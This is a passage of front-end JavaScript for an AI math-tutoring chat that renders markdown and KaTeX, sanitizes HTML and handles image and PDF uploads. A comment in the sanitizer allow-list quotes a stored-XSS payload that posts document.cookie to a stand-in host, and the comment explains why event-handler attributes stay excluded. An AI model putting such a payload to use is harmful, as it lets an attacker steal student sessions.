        // Restore LaTeX blocks — render to KaTeX HTML inline (synchronous)
        latexBlocks.forEach((block, index) => {
            html = html.replace(`@@LATEX_BLOCK_${index}@@`, renderKatex(block.math, block.display));
        });

        // Restore visual blocks
        visualBlocks.forEach((block, index) => {
            html = html.replace(`@@VISUAL_BLOCK_${index}@@`, block);
        });

        // Sanitize — KaTeX output uses spans with classes + inline styles
        if (_DOMPurify) {
            html = _DOMPurify.sanitize(html, {
                ALLOWED_TAGS: [
                    // Markdown output
                    'p', 'br', 'strong', 'em', 'u', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote',
                    'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'a', 'span', 'div', 'label',
                    // Form elements for interactive visuals
                    'input', 'button',
                    // SVG elements for charts/graphs
                    'svg', 'g', 'path', 'line', 'circle', 'rect', 'polygon', 'text', 'tspan',
                    'defs', 'linearGradient', 'stop',
                    // Images
                    'img',
                    // KaTeX uses math/semantics/annotation elements
                    'math', 'semantics', 'annotation', 'mrow', 'mi', 'mo', 'mn', 'ms',
                    'mfrac', 'msup', 'msub', 'msubsup', 'mover', 'munder', 'munderover',
                    'msqrt', 'mroot', 'mtable', 'mtr', 'mtd', 'mtext', 'mspace', 'mpadded',
                    'menclose', 'mglyph', 'mstyle', 'merror', 'mprescripts', 'mmultiscripts'
                ],
                ALLOWED_ATTR: [
                    'href', 'class', 'target', 'rel', 'id', 'style', 'title', 'alt', 'src',
                    // SVG attributes
                    'viewBox', 'width', 'height', 'fill', 'stroke', 'stroke-width', 'stroke-dasharray', 'preserveAspectRatio',
                    'x', 'y', 'x1', 'y1', 'x2', 'y2', 'cx', 'cy', 'r', 'rx', 'ry', 'd', 'points',
                    'text-anchor', 'font-size', 'font-weight', 'transform', 'transform-origin',
                    'offset', 'stroke-linecap', 'stroke-linejoin', 'opacity',
                    // Form/interactive attributes.
                    // NEVER add on* event-handler attributes here. DOMPurify does not
                    // special-case them: whitelisting 'onclick' whitelists arbitrary
                    // JavaScript, and its URI check passes values like "alert(1)". With
                    // 'oninput'/'onclick' present, a student typing
                    //   <button onclick="fetch('//x/?c='+document.cookie)">solve</button>
                    // into the chat box got it back verbatim, stored, and re-fired on
                    // every conversation reload. Interactive visuals do not need these —
                    // inlineChatVisuals.initializeVisuals() binds every handler with
                    // addEventListener after insertion.
                    'type', 'min', 'max', 'value', 'step',
                    // <ol start="N">: marked resumes a numbered list at N when a
                    // bullet block interrupts it. Without 'start' every step of
                    // a tutor's "1. … 2. … 3." rendered as "1." (2026-09-15).
                    'start',
                    // Data attributes for visuals
                    'data-config', 'data-diagram-id', 'data-value', 'data-label',
                    // KaTeX attributes
                    'aria-hidden', 'encoding', 'mathvariant', 'stretchy', 'fence',
                    'separator', 'lspace', 'rspace', 'accent', 'accentunder',
                    'columnalign', 'rowalign', 'columnspacing', 'rowspacing',
                    'columnlines', 'rowlines', 'frame', 'framespacing',
                    'displaystyle', 'scriptlevel', 'minsize', 'maxsize',
                    'xmlns'
                ]
            });
        }

        return html;
    }

    /**
     * Re-render any raw \(...\) or \[...\] text in a DOM element using KaTeX.
     * Used by equation editor insertion and step reveals.
     * Synchronous — no debounce needed.
     */
    function renderMathInElement(element) {
        if (!window.katex || !element) return;
        // Find text nodes containing \( or \[ and render them
        const walker = document.createTreeWalker(element, NodeFilter.SHOW_TEXT, null);
        const textNodes = [];
        let node;
        while (node = walker.nextNode()) textNodes.push(node);

        textNodes.forEach(textNode => {
            const text = textNode.textContent;
            if (!text || (!text.includes('\\(') && !text.includes('\\['))) return;

            // Skip text nodes inside already-rendered KaTeX elements to prevent
            // double-rendering (e.g. annotation elements contain raw LaTeX source)
            let ancestor = textNode.parentElement;
            while (ancestor && ancestor !== element) {
                if (ancestor.classList && ancestor.classList.contains('katex')) return;
                ancestor = ancestor.parentElement;
            }

            const span = document.createElement('span');
            // Replace \(...\) and \[...\] with rendered KaTeX
            let html = text;
            html = html.replace(/\\\[([\s\S]*?)\\\]/g, (_, math) => renderKatex(math, true));
            html = html.replace(/\\\(([\s\S]*?)\\\)/g, (_, math) => renderKatex(math, false));

            if (html !== text) {
                span.innerHTML = html;
                textNode.parentNode.replaceChild(span, textNode);
            }
        });
    }

    // autoConvertMathNotation removed — markdown-it-texmath handles \(...\)
    // and \[...\] delimiters natively. Server-side normalizeLatex converts
    // bare math ($...$, bare commands) to proper delimiters before we get here.
    // Keeping a no-op stub for backward compatibility with external callers.
    function autoConvertMathNotation(text) { return text; }
    window.autoConvertMathNotation = autoConvertMathNotation;

  // ============================================
  // ELEGANT MULTI-FILE UPLOAD SYSTEM
  // ============================================

  let attachedFiles = []; // Array to hold multiple files
  const MAX_FILES = 10; // Maximum number of files per upload

  /**
   * Handle file upload - supports single or multiple files
   * @param {File|FileList} files - File or FileList object
   */
  window.handleFileUpload = function(files) {
    console.log('[handleFileUpload] Called with files:', files);
    if (!files) {
      console.warn('[handleFileUpload] No files provided');
      return;
    }

    // Convert FileList or Array to Array if needed
    // Handle both FileList (from input) and Array (from drag-drop/file-upload.js)
    let fileArray;
    if (files instanceof FileList) {
      fileArray = Array.from(files);
    } else if (Array.isArray(files)) {
      fileArray = files; // Already an array, don't wrap again!
    } else {
      fileArray = [files]; // Single file, wrap it
    }
    console.log('[handleFileUpload] Processing', fileArray.length, 'file(s)');
    console.log('[handleFileUpload] fileArray:', fileArray);
    console.log('[handleFileUpload] About to enter forEach loop...');

    // Check if adding these files would exceed the limit
    if (attachedFiles.length + fileArray.length > MAX_FILES) {
      showToast(`Maximum ${MAX_FILES} files allowed. You have ${attachedFiles.length} files already.`, 3000);
      return;
    }

    // Validate and add files
    console.log('[handleFileUpload] Starting forEach on', fileArray.length, 'files');
    fileArray.forEach((file, index) => {
      console.log(`[handleFileUpload] forEach iteration ${index + 1}/${fileArray.length}`);
      console.log('[handleFileUpload] Validating file:', file.name, 'Type:', file.type, 'Size:', file.size);

      // Check file size (10MB limit)
      if (file.size > 10 * 1024 * 1024) {
        console.warn('[handleFileUpload] File too large:', file.name, file.size);
        showToast(`File too large: ${file.name} (max 10MB)`, 3000);
        return;
      }

      // Check file type - added image/svg+xml for SVG support
      const validTypes = [
        'image/png',
        'image/jpeg',
        'image/jpg',
        'image/webp',
        'image/heic',
        'image/svg+xml',  // Added SVG support
        'application/pdf'
      ];
      if (!validTypes.includes(file.type)) {
        console.warn('[handleFileUpload] Invalid file type:', file.name, file.type);
        showToast(`Invalid file type: ${file.name} (${file.type}). Please upload images (PNG, JPG, WebP, SVG) or PDFs.`, 4000);
        return;
      }

      console.log('[handleFileUpload] ✅ File passed validation:', file.name);

      // Add unique ID to file
      file.uploadId = `file-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;

      // Add to attached files
      attachedFiles.push(file);
      console.log('[handleFileUpload] Added file to attachedFiles. Total files:', attachedFiles.length);

      // Create file card
      console.log('[handleFileUpload] Calling createFileCard for:', file.name);
      createFileCard(file);
    });

    // Clear file input
    const fileInput = document.getElementById("file-input");
    if (fileInput) fileInput.value = "";
  }

  /**
   * Create a beautiful file card with preview
   * @param {File} file - File object with uploadId
   */
  function createFileCard(file) {
    console.log('[createFileCard] Called for file:', file.name, 'Type:', file.type);
    const container = document.getElementById('file-grid-container');
    if (!container) {
      console.error('[createFileCard] ERROR: file-grid-container not found in DOM!');
      return;
    }
    console.log('[createFileCard] Container found:', container);

    const card = document.createElement('div');
    card.className = 'file-card';
    card.setAttribute('data-file-id', file.uploadId);

    const isPDF = file.type === 'application/pdf';

    // Helper function to format file size
    const formatSize = (bytes) => {
      if (bytes < 1024) return bytes + ' B';
      if (bytes < 1048576) return (bytes / 1024).toFixed(1) + ' KB';
      return (bytes / 1048576).toFixed(1) + ' MB';
    };

    if (isPDF) {
      // PDF card with icon and info
      card.innerHTML = `
        <button class="file-card-remove" onclick="removeFile('${file.uploadId}')" title="Remove">×</button>
        <div class="file-card-pdf-icon">
          <i class="fas fa-file-pdf"></i>
        </div>
        <div class="file-card-info">
          <span class="file-card-name" title="${escapeHtml(file.name)}">${escapeHtml(file.name)}</span>
          <span class="file-card-size">${formatSize(file.size)}</span>
        </div>
      `;
    } else {
      // Image: the card stays a plain thumbnail. The smart action chooser
      // (hint + chips) is rendered in a full-width bar above the compose row
      // — NOT inside this narrow thumbnail cell, which clipped it. See
      // decorateSmartCard → the suggestion bar.
      card.style.padding = '0'; // Remove padding for images
      const reader = new FileReader();
      reader.onload = (e) => {
        card.innerHTML = `
          <button class="file-card-remove" onclick="removeFile('${file.uploadId}')" title="Remove">×</button>
          <img src="${e.target.result}" class="file-card-preview" alt="${escapeHtml(file.name)}" title="${escapeHtml(file.name)}"/>
        `;
        // Classify the image, then surface the suggested one-tap action in the
        // suggestion bar above the input. Falls back to a neutral chooser.
        decorateSmartCard(file);
      };
      reader.readAsDataURL(file);
    }

    container.appendChild(card);
    console.log('[createFileCard] Card appended to container. Container children:', container.children.length);

    // Force container to be visible (in case :empty CSS isn't updating)
    container.style.display = 'grid';
    console.log('[createFileCard] Forced container display to grid');
  }

  /**
   * Remove a file from the upload queue
   * @param {string} fileId - Upload ID of the file
   */
  window.removeFile = function(fileId) {
    // Remove from array
    attachedFiles = attachedFiles.filter(f => f.uploadId !== fileId);

    // Remove card with animation
    const card = document.querySelector(`[data-file-id="${fileId}"]`);
    if (card) {
      card.style.animation = 'fileCardExit 0.3s ease-out';
      setTimeout(() => {
        card.remove();
        // Drop the suggestion bar once no image cards remain to act on.
        const container = document.getElementById('file-grid-container');
        if (!container || !container.querySelector('.file-card-preview')) {
          clearSuggestBar();
        }
      }, 300);
    }
  };

  /**
   * Clear all attached files
   */
  function clearAllFiles() {
    attachedFiles = [];
    const container = document.getElementById('file-grid-container');
    if (container) container.innerHTML = '';
    clearSuggestBar();
  }

  /**
   * Render a work-check breakdown for a historical conversation message.
   * Fetches the GradingResult by id and asks show-your-work.js to render
   * the same inline card as fresh submissions.
   */
  window.renderHistoricalWorkCheck = async function(resultId) {
    if (!resultId) return;
    // Reserve a placeholder slot so the card lands in the right chronological spot.
    const placeholder = document.createElement('div');
    placeholder.className = 'work-check-message work-check-loading';
    placeholder.innerHTML = '<div class="work-check-card"><em>Loading work check…</em></div>';
    const chatContainer = document.getElementById('chat-messages-container') || document.getElementById('chat-messages');
    chatContainer?.appendChild(placeholder);

    try {
      const response = await csrfFetch(`/api/grade-work/${resultId}`, { credentials: 'include' });
      if (!response.ok) throw new Error('Failed to load work check');
      const data = await response.json();
      if (!data.success || !data.result) throw new Error('Missing result');

      if (window.showYourWork && typeof window.showYourWork.buildInlineWorkCard === 'function') {
        const card = window.showYourWork.buildInlineWorkCard(data.result);
        if (card) {
          placeholder.replaceWith(card);
          if (typeof window.showYourWork.typesetMath === 'function') {
            window.showYourWork.typesetMath(card);
          }
        } else {
          placeholder.remove();
        }
      } else {
        placeholder.remove();
      }
    } catch (err) {
      console.warn('[renderHistoricalWorkCheck] failed:', err);
      placeholder.remove();
    }
  };

  /**
   * Route an attached image through /api/grade-work without leaving the chat.
   * On success the server appends a work-check message and tutor greeting to
   * the active conversation; show-your-work.js renders the breakdown card.
   */
  window.runWorkCheckFromChat = async function(file) {
    if (!file) return;
    const card = document.querySelector(`[data-file-id="${file.uploadId}"]`);
    // Loading + restore live on the suggestion bar (the chooser moved there).
    const bar = document.getElementById('smart-suggest-bar');
    const barHtml = bar ? bar.innerHTML : null;
    if (bar) bar.innerHTML = '<span class="ssb-hint"><i class="fas fa-spinner fa-spin"></i> Checking your work…</span>';

    try {
      const formData = new FormData();
      formData.append('file', file);
      const prevId = window.showYourWork?.lastResultId;
      if (prevId) formData.append('previousAttemptId', prevId);

      const response = await csrfFetch('/api/grade-work', {
        method: 'POST',
        credentials: 'include',
        body: formData
      });

      if (!response.ok) {
        let errMsg = 'Failed to check your work.';
        if (response.status === 429) errMsg = 'Too many requests — wait a moment and try again.';
        else { try { const err = await response.json(); errMsg = err.message || errMsg; } catch {} }
        throw new Error(errMsg);
      }

      const result = await response.json();

      // Remove the file from the attach queue so it doesn't get double-sent.
      attachedFiles = attachedFiles.filter(f => f.uploadId !== file.uploadId);
      if (card) card.remove();
      clearSuggestBar();

      // Render the breakdown inline (same content as the modal) and surface
      // the tutor greeting. Reuses the show-your-work instance so the modal
      // stays in sync for "Open full view".
      if (window.showYourWork && typeof window.showYourWork.addWorkSnippetToChat === 'function') {
        window.showYourWork.analysisResult = result;
        window.showYourWork.lastResultId = result.id || null;
        if (!window.showYourWork._renderedInChatIds) window.showYourWork._renderedInChatIds = new Set();
        if (result.id) window.showYourWork._renderedInChatIds.add(result.id);
        window.showYourWork.addWorkSnippetToChat(result);
      }
    } catch (err) {
      console.error('[runWorkCheckFromChat] error:', err);
      if (typeof showToast === 'function') showToast(err.message || 'Could not check your work right now.', 4000);
      // Restore the suggestion bar so the student can retry or pick another path.
      if (bar && barHtml != null) {
        bar.innerHTML = barHtml;
        bindSmartActions(bar, file);
      }
    }
  };

  /**
   * Suggestion bar — a full-width strip ABOVE the compose row that surfaces the
   * classifier's suggested one-tap action for an attached image. It lives above
   * the input, NOT inside the narrow thumbnail file-card, so it can never be
   * clipped by the file grid.
   *
   * Both primary chips ("Check my work", "Help me with this") feed the ONE chat
   * conversation — the tutor sees the image (and keeps seeing it across turns
   * via the active-worksheet vision pin). The classifier only pre-selects which
   * framing is likely. A subordinate "scored breakdown" runs the opt-in gamified
   * grade-work path (per-problem score + XP + badges).
   */
  function getSuggestBar() {
    let bar = document.getElementById('smart-suggest-bar');
    if (!bar) {
      bar = document.createElement('div');
      bar.id = 'smart-suggest-bar';
      bar.className = 'smart-suggest-bar';
      const compose = document.querySelector('.imessage-compose-bar');
      if (!compose || !compose.parentNode) return null;
      compose.parentNode.insertBefore(bar, compose);
    }
    return bar;
  }

  function clearSuggestBar() {
    document.getElementById('smart-suggest-bar')?.remove();
  }

  function isFileAttached(file) {
    return attachedFiles.some(f => f.uploadId === file.uploadId);
  }

  async function decorateSmartCard(file) {
    const smartEnabled = !(window.MM_FEATURES && window.MM_FEATURES.smartUpload === false);

    const bar = getSuggestBar();
    if (bar) bar.innerHTML = '<span class="ssb-hint"><i class="fas fa-spinner fa-spin"></i> Reading your math…</span>';

    let cls = null;
    if (smartEnabled) {
      try {
        const formData = new FormData();
        formData.append('file', file);
        const resp = await csrfFetch('/api/upload/classify', {
          method: 'POST',
          credentials: 'include',
          body: formData
        });
        if (resp.ok) cls = await resp.json();
      } catch (err) {
        console.debug('[smartUpload] classify failed, using neutral chooser:', err && err.message);
      }
    }

    // File may have been removed while we waited — don't show a stale bar.
    if (!isFileAttached(file)) { clearSuggestBar(); return; }

    renderSuggestBar(file, cls);
  }

  function renderSuggestBar(file, cls) {
    const bar = getSuggestBar();
    if (!bar) return;

    const intent = cls && cls.intent ? cls.intent : 'ambiguous';
    const reason = cls && cls.reason ? String(cls.reason) : '';
    const suggestCheck = intent === 'check_work';
    const suggestHelp = intent === 'get_help';

    const hint = suggestCheck
      ? (reason ? `Looks like you've worked this — ${reason}.` : 'Looks like you’ve worked this out.')
      : suggestHelp
        ? 'Looks like a fresh problem.'
        : 'What would you like to do with this?';

    bar.innerHTML = `
      <span class="ssb-hint">${escapeHtml(hint)}</span>
      <div class="ssb-actions">
        <button class="fcs-chip fcs-check${suggestCheck ? ' fcs-suggested' : ''}" type="button" title="Send to your tutor to check your work">
          <i class="fas fa-clipboard-check"></i> Check my work${suggestCheck ? ' <span class="fcs-tag">Suggested</span>' : ''}
        </button>
        <button class="fcs-chip fcs-help${suggestHelp ? ' fcs-suggested' : ''}" type="button" title="Send to your tutor for help">
          <i class="fas fa-comments"></i> Help me with this${suggestHelp ? ' <span class="fcs-tag">Suggested</span>' : ''}
        </button>
        <button class="fcs-scored" type="button" title="Get a per-problem scored breakdown with XP and badges">
          <i class="fas fa-clipboard-list"></i> Scored breakdown
        </button>
      </div>
    `;

    bindSmartActions(bar, file);
  }

  /**
   * Bind the suggestion-bar actions. Both primary chips feed ONE conversation
   * (the tutor sees the image via the active-worksheet vision pin). The scored
   * breakdown is opt-in enrichment using the dedicated grade-work pipeline.
   */
  function bindSmartActions(scope, file) {
    scope.querySelector('.fcs-check')?.addEventListener('click', () => sendForCheck());
    scope.querySelector('.fcs-help')?.addEventListener('click', () => sendForHelp());
    scope.querySelector('.fcs-scored')?.addEventListener('click', () => runWorkCheckFromChat(file));
  }

  /**
   * Send the already-attached image through the normal chat pipeline with a
   * default framing message (the file is in attachedFiles from handleFileUpload).
   * "Check my work" and "Help me" differ only by the message — both land in the
   * one conversation where the tutor can see the work and discuss it across
   * turns ("am I on track?", "check #7").
   */
  function sendAttachedWithDefault(defaultMsg) {
    const userInput = document.getElementById('user-input');
    if (userInput && !userInput.textContent.trim()) {
      userInput.textContent = defaultMsg;
      userInput.dispatchEvent(new Event('input', { bubbles: true }));
    }
    const sendBtn = document.getElementById('send-button');
    if (sendBtn && !sendBtn.disabled) sendBtn.click();
    // Action taken — the suggestion bar's job is done.
    clearSuggestBar();
  }

  function sendForCheck() {
    sendAttachedWithDefault("Can you check my work and tell me if I'm on the right track?");
  }

  function sendForHelp() {
    sendAttachedWithDefault('Can you help me with this?');
  }

  /**
   * Escape HTML to prevent XSS
   * @param {string} text - Text to escape
   * @returns {string} Escaped text
   */
  function escapeHtml(text) {
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;
  }

  // Legacy function for backward compatibility
  function removeAttachedFile() {
    clearAllFiles();
  }

  // Show file pill for attached file
  function showFilePill(fileName) {
    const fileGridContainer = document.getElementById('file-grid-container');
    if (!fileGridContainer) return;

    fileGridContainer.innerHTML = `
      <div class="file-pill">
        <span class="file-name">📎 ${escapeHtml(fileName)}</span>
        <button class="remove-file-btn" onclick="removeAttachedFile()">×</button>
      </div>
    `;
  }
	
    // ── Transcript attachments (uploaded images / PDFs) ─────────────────
    // Inject styles once for inline attachment thumbnails + the image lightbox.
    function ensureAttachmentStyles() {
        if (document.getElementById('msg-attachment-styles')) return;
        const style = document.createElement('style');
        style.id = 'msg-attachment-styles';
        style.textContent = ''
            + '.msg-attachments{display:flex;flex-wrap:wrap;gap:8px;margin-top:8px;}'
            + '.msg-attachment-img{max-width:220px;max-height:220px;border-radius:10px;cursor:zoom-in;'
            + 'border:1px solid rgba(0,0,0,.08);object-fit:cover;display:block;}'
            + '.msg-attachment-pdf{display:inline-flex;align-items:center;gap:8px;padding:10px 14px;'
            + 'border-radius:10px;background:rgba(18,179,179,.12);color:#0d7a7a;text-decoration:none;'
            + 'font-weight:600;font-size:.9rem;}'
            + '.msg-attachment-pdf i{font-size:1.1rem;}'
            + '.img-lightbox-overlay{position:fixed;inset:0;background:rgba(0,0,0,.82);z-index:11000;'
            + 'display:flex;align-items:center;justify-content:center;padding:24px;cursor:zoom-out;}'
            + '.img-lightbox-overlay img{max-width:96vw;max-height:92vh;border-radius:8px;'
            + 'box-shadow:0 10px 50px rgba(0,0,0,.5);}'
            + '.img-lightbox-close{position:absolute;top:16px;right:22px;font-size:2.2rem;color:#fff;'
            + 'background:none;border:none;cursor:pointer;line-height:1;}';
        document.head.appendChild(style);
    }

    // Open an uploaded image full-size. Click anywhere or press Esc to close.
    function openImageLightbox(src) {
        ensureAttachmentStyles();
        const overlay = document.createElement('div');
        overlay.className = 'img-lightbox-overlay';
        const img = document.createElement('img');
        img.src = src;
        img.alt = 'Uploaded image (full size)';
        const close = document.createElement('button');
        close.className = 'img-lightbox-close';
        close.setAttribute('aria-label', 'Close');
        close.innerHTML = '&times;';
        overlay.appendChild(img);
        overlay.appendChild(close);
        function dismiss() { overlay.remove(); document.removeEventListener('keydown', onKey); }
        function onKey(e) { if (e.key === 'Escape') dismiss(); }
        overlay.addEventListener('click', dismiss);
        document.addEventListener('keydown', onKey);
        document.body.appendChild(overlay);
    }
    window.openImageLightbox = openImageLightbox;

    // Build the attachment row for a message bubble.
    // `attachments` is an array of { url, fileType } where fileType is 'image'|'pdf'.
    function buildAttachmentsEl(attachments) {
        if (!attachments || !attachments.length) return null;
        ensureAttachmentStyles();
        const wrap = document.createElement('div');
        wrap.className = 'msg-attachments';
        attachments.forEach(att => {
            if (!att || !att.url) return;
            if (att.fileType === 'pdf') {
                const chip = document.createElement('a');
                chip.className = 'msg-attachment-pdf';
                chip.href = att.url;
                chip.target = '_blank';
                chip.rel = 'noopener';
                chip.innerHTML = '<i class="fas fa-file-pdf"></i><span>PDF</span>';
                wrap.appendChild(chip);
            } else {
                const img = document.createElement('img');
                img.className = 'msg-attachment-img';
                img.src = att.url;
                img.alt = 'Uploaded image';
                img.loading = 'lazy';
                img.addEventListener('click', () => openImageLightbox(att.url));
                // If a persisted image can't be served (e.g. retention sweep), drop it quietly.
                img.addEventListener('error', () => img.remove());
                wrap.appendChild(img);
            }
        });
        return wrap.children.length ? wrap : null;
    }

    // Set only while history is being replayed (updateChatForSession).
    let historyAuthorTutorId = null;

    function appendMessage(text, sender, graphData = null, isMasteryQuiz = false, attachments = null, sentAt = null) {
        if (!text && !graphData && !(attachments && attachments.length)) return;

        if (!chatBox) return;

        // Create message container with avatar
        const messageContainer = document.createElement("div");
        messageContainer.className = `message-container ${sender}`;

        // Add avatar for AI messages
        if (sender === 'ai' && currentUser && currentUser.selectedTutorId) {
            const avatar = document.createElement("div");
            avatar.className = "message-avatar";
            // A replayed message keeps the face of the tutor who wrote it: a
            // conversation carried over from the homepage preview was written
            // by another tutor, and it showed the new tutor's portrait beside
            // "I'm Mr. Nappier".
            const authorId = (historyAuthorTutorId && TUTOR_CONFIG[historyAuthorTutorId]) ? historyAuthorTutorId : currentUser.selectedTutorId;
            const tutor = TUTOR_CONFIG[authorId] || TUTOR_CONFIG.default;
            const portraitSrc = (window.getTutorPortraitSrc && window.getTutorPortraitSrc(authorId)) || `/images/tutor_avatars/${tutor.image}`;
            avatar.innerHTML = `<img src="${portraitSrc}" alt="${tutor.name}" />`;
            messageContainer.appendChild(avatar);
        }

        // Add avatar for user messages
        if (sender === 'user' && currentUser) {
            const avatar = document.createElement("div");
            avatar.className = "message-avatar";

            // DiceBear avatar or initial fallback
            const myAvatarUrl = resolveAvatarUrl(currentUser);
            if (myAvatarUrl) {
                const avatarImg = document.createElement('img');
                avatarImg.src = myAvatarUrl;
                avatarImg.alt = 'My Avatar';
                // The picture comes from an avatar service a school filter may
                // block; a broken-image icon beside every message is worse
                // than the initial.
                avatarImg.onerror = () => { avatar.innerHTML = userInitialBadge(currentUser); };
                avatar.innerHTML = '';
                avatar.appendChild(avatarImg);
            } else {
                avatar.innerHTML = userInitialBadge(currentUser);
            }
            messageContainer.appendChild(avatar);
        }

        const bubble = document.createElement("div");
        bubble.className = `message ${sender}`;
        bubble.id = `message-${Date.now()}-${Math.random()}`;
        bubble.dataset.messageIndex = messageIndexCounter++; // Track index for reactions
        bubble.dataset.rawText = text || ''; // Store raw text for TTS (avoids KaTeX DOM triple-read)
        if (isMasteryQuiz) { bubble.classList.add('mastery-quiz'); }

        // Add animation class for entrance
        bubble.classList.add('message-enter');

        const textNode = document.createElement('span');
        textNode.className = 'message-text';
        
        if (sender === 'ai') {
            // Single-pass markdown + KaTeX rendering
            textNode.innerHTML = renderMarkdownMath(text);
        } else {
            // User messages: render markdown+math too (for equations they type)
            textNode.innerHTML = renderMarkdownMath(text);
        }
        bubble.appendChild(textNode);

        // Render uploaded-file attachments (images open full-size on click).
        const attachmentsEl = buildAttachmentsEl(attachments);
        if (attachmentsEl) bubble.appendChild(attachmentsEl);

        // Handle Visual Step Breadcrumbs: [STEPS]...[/STEPS] with animated reveal
        if (sender === 'ai' && text && text.includes('[STEPS]')) {
            const stepsRegex = /\[STEPS\]([\s\S]*?)\[\/STEPS\]/g;
            let match;
            while ((match = stepsRegex.exec(text)) !== null) {
                const stepsContent = match[1].trim();
                const lines = stepsContent.split('\n').map(l => l.trim()).filter(l => l);

                if (lines.length > 0) {
                    const stepsId = `steps-${Date.now()}-${Math.random().toString(36).slice(2, 6)}`;
                    const stepsContainer = document.createElement('div');
                    stepsContainer.className = 'visual-steps-container';
                    stepsContainer.id = stepsId;

                    // Build step elements (hidden initially except first)
                    const stepElements = [];
                    lines.forEach((line, index) => {
                        const isEquation = /[=+\-*/]|\\[a-z]+/.test(line);

                        const stepWrapper = document.createElement('div');
                        stepWrapper.className = 'step-reveal-item';
                        stepWrapper.dataset.stepIndex = index;
                        // First step visible, rest hidden
                        if (index > 0) {
                            stepWrapper.classList.add('step-hidden');
                        } else {
                            stepWrapper.classList.add('step-visible');
                        }

                        const lineDiv = document.createElement('div');
                        lineDiv.className = isEquation ? 'step-equation' : 'step-explanation';

                        if (isEquation && !line.includes('\\(')) {
                            lineDiv.innerHTML = `\\(${line}\\)`;
                        } else {
                            lineDiv.textContent = line;
                        }

                        stepWrapper.appendChild(lineDiv);
                        stepElements.push(stepWrapper);
                        stepsContainer.appendChild(stepWrapper);

                        // Add arrow (hidden until both steps are revealed)
                        if (index < lines.length - 1 && isEquation) {
                            const arrow = document.createElement('div');
                            arrow.className = 'step-arrow step-hidden';
                            arrow.dataset.stepIndex = index;
                            arrow.innerHTML = '↓';
                            stepsContainer.appendChild(arrow);
                        }
                    });

                    // Progress indicator and controls
                    const controlsDiv = document.createElement('div');
                    controlsDiv.className = 'step-controls';

                    const progressDiv = document.createElement('div');
                    progressDiv.className = 'step-progress';
                    progressDiv.innerHTML = `<span class="step-progress-text">Step 1 of ${lines.length}</span>`;
                    const progressBar = document.createElement('div');
                    progressBar.className = 'step-progress-bar';
                    progressBar.innerHTML = `<div class="step-progress-fill" style="width: ${(1 / lines.length) * 100}%"></div>`;
                    progressDiv.appendChild(progressBar);

                    const nextBtn = document.createElement('button');
                    nextBtn.className = 'step-next-btn';
                    nextBtn.innerHTML = 'Next Step <span class="step-next-arrow">→</span>';
                    nextBtn.dataset.currentStep = '0';
                    nextBtn.dataset.totalSteps = lines.length.toString();
                    nextBtn.dataset.stepsId = stepsId;

                    nextBtn.addEventListener('click', function() {
                        const current = parseInt(this.dataset.currentStep);
                        const total = parseInt(this.dataset.totalSteps);
                        const container = document.getElementById(this.dataset.stepsId);
                        if (!container) return;

                        const nextIndex = current + 1;
                        if (nextIndex >= total) return;

                        // Reveal the next step
                        const nextStep = container.querySelector(`.step-reveal-item[data-step-index="${nextIndex}"]`);
                        if (nextStep) {
                            nextStep.classList.remove('step-hidden');
                            nextStep.classList.add('step-visible', 'step-animate-in');
                        }

                        // Reveal the arrow before this step
                        const arrow = container.querySelector(`.step-arrow[data-step-index="${current}"]`);
                        if (arrow) {
                            arrow.classList.remove('step-hidden');
                            arrow.classList.add('step-visible', 'step-animate-in');
                        }

                        // Update progress
                        this.dataset.currentStep = nextIndex.toString();
                        const progressText = container.querySelector('.step-progress-text');
                        const progressFill = container.querySelector('.step-progress-fill');
                        if (progressText) progressText.textContent = `Step ${nextIndex + 1} of ${total}`;
                        if (progressFill) progressFill.style.width = `${((nextIndex + 1) / total) * 100}%`;

                        // Re-render math in the revealed step
                        if (nextStep && typeof renderMathInElement === 'function') {
                            renderMathInElement(nextStep);
                        }

                        // Last step reached - change button
                        if (nextIndex >= total - 1) {
                            this.innerHTML = 'All steps revealed ✓';
                            this.classList.add('step-btn-done');
                            this.disabled = true;
                        }

                        // Scroll to the new step
                        nextStep?.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
                    });

                    controlsDiv.appendChild(progressDiv);
                    controlsDiv.appendChild(nextBtn);
                    stepsContainer.appendChild(controlsDiv);

                    bubble.appendChild(stepsContainer);
                }
            }
            // Remove [STEPS]...[/STEPS] tags from displayed text
            textNode.innerHTML = textNode.innerHTML.replace(stepsRegex, '');
        }

        // Handle Color-Coded Highlights: [OLD:text] and [NEW:text]
        if (sender === 'ai' && textNode.innerHTML) {
            // Highlight removed/changed terms in red
            textNode.innerHTML = textNode.innerHTML.replace(/\[OLD:([^\]]+)\]/g,
                '<span style="background: #fee2e2; color: #991b1b; padding: 2px 6px; border-radius: 4px; text-decoration: line-through; font-weight: 600;">$1</span>');

            // Highlight new/added terms in green
            textNode.innerHTML = textNode.innerHTML.replace(/\[NEW:([^\]]+)\]/g,
                '<span style="background: #d1fae5; color: #065f46; padding: 2px 6px; border-radius: 4px; font-weight: 600;">$1</span>');

            // Highlight focus terms in blue (what we're working on)
            textNode.innerHTML = textNode.innerHTML.replace(/\[FOCUS:([^\]]+)\]/g,
                '<span style="background: #dbeafe; color: #1e40af; padding: 2px 6px; border-radius: 4px; font-weight: 600; border: 2px solid #3b82f6;">$1</span>');
        }

        if (graphData) {
            const graphContainer = document.createElement('div');
            const graphId = 'graph-container-' + Date.now();
            graphContainer.id = graphId;
            graphContainer.className = 'graph-render-area';
            bubble.appendChild(graphContainer);
            setTimeout(() => {
                try {
                    if (window.MathGraph) {
                        // Normalize function string (e.g. "tangent" → "tan(x)")
                        let fn = graphData.function;
                        if (window.inlineChatVisuals && typeof window.inlineChatVisuals.normalizeFunctionString === 'function') {
                            fn = window.inlineChatVisuals.normalizeFunctionString(fn);
                        }
                        new MathGraph(graphContainer, {
                            fn: fn,
                            xMin: graphData.xMin ?? -10,
                            xMax: graphData.xMax ?? 10,
                            yMin: graphData.yMin ?? null,
                            yMax: graphData.yMax ?? null,
                            title: graphData.title || '',
                            interactive: true
                        });
                    } else {
                        graphContainer.innerHTML = '<div class="icv-error">Graph engine not loaded</div>';
                    }
                } catch (e) {
                    console.error("Graphing error:", e);
                    graphContainer.innerHTML = "Could not render graph.";
                }
            }, 0);
        }
        
        if (sender === 'ai') {
            const playBtn = document.createElement("button");
            playBtn.className = "play-audio-btn";
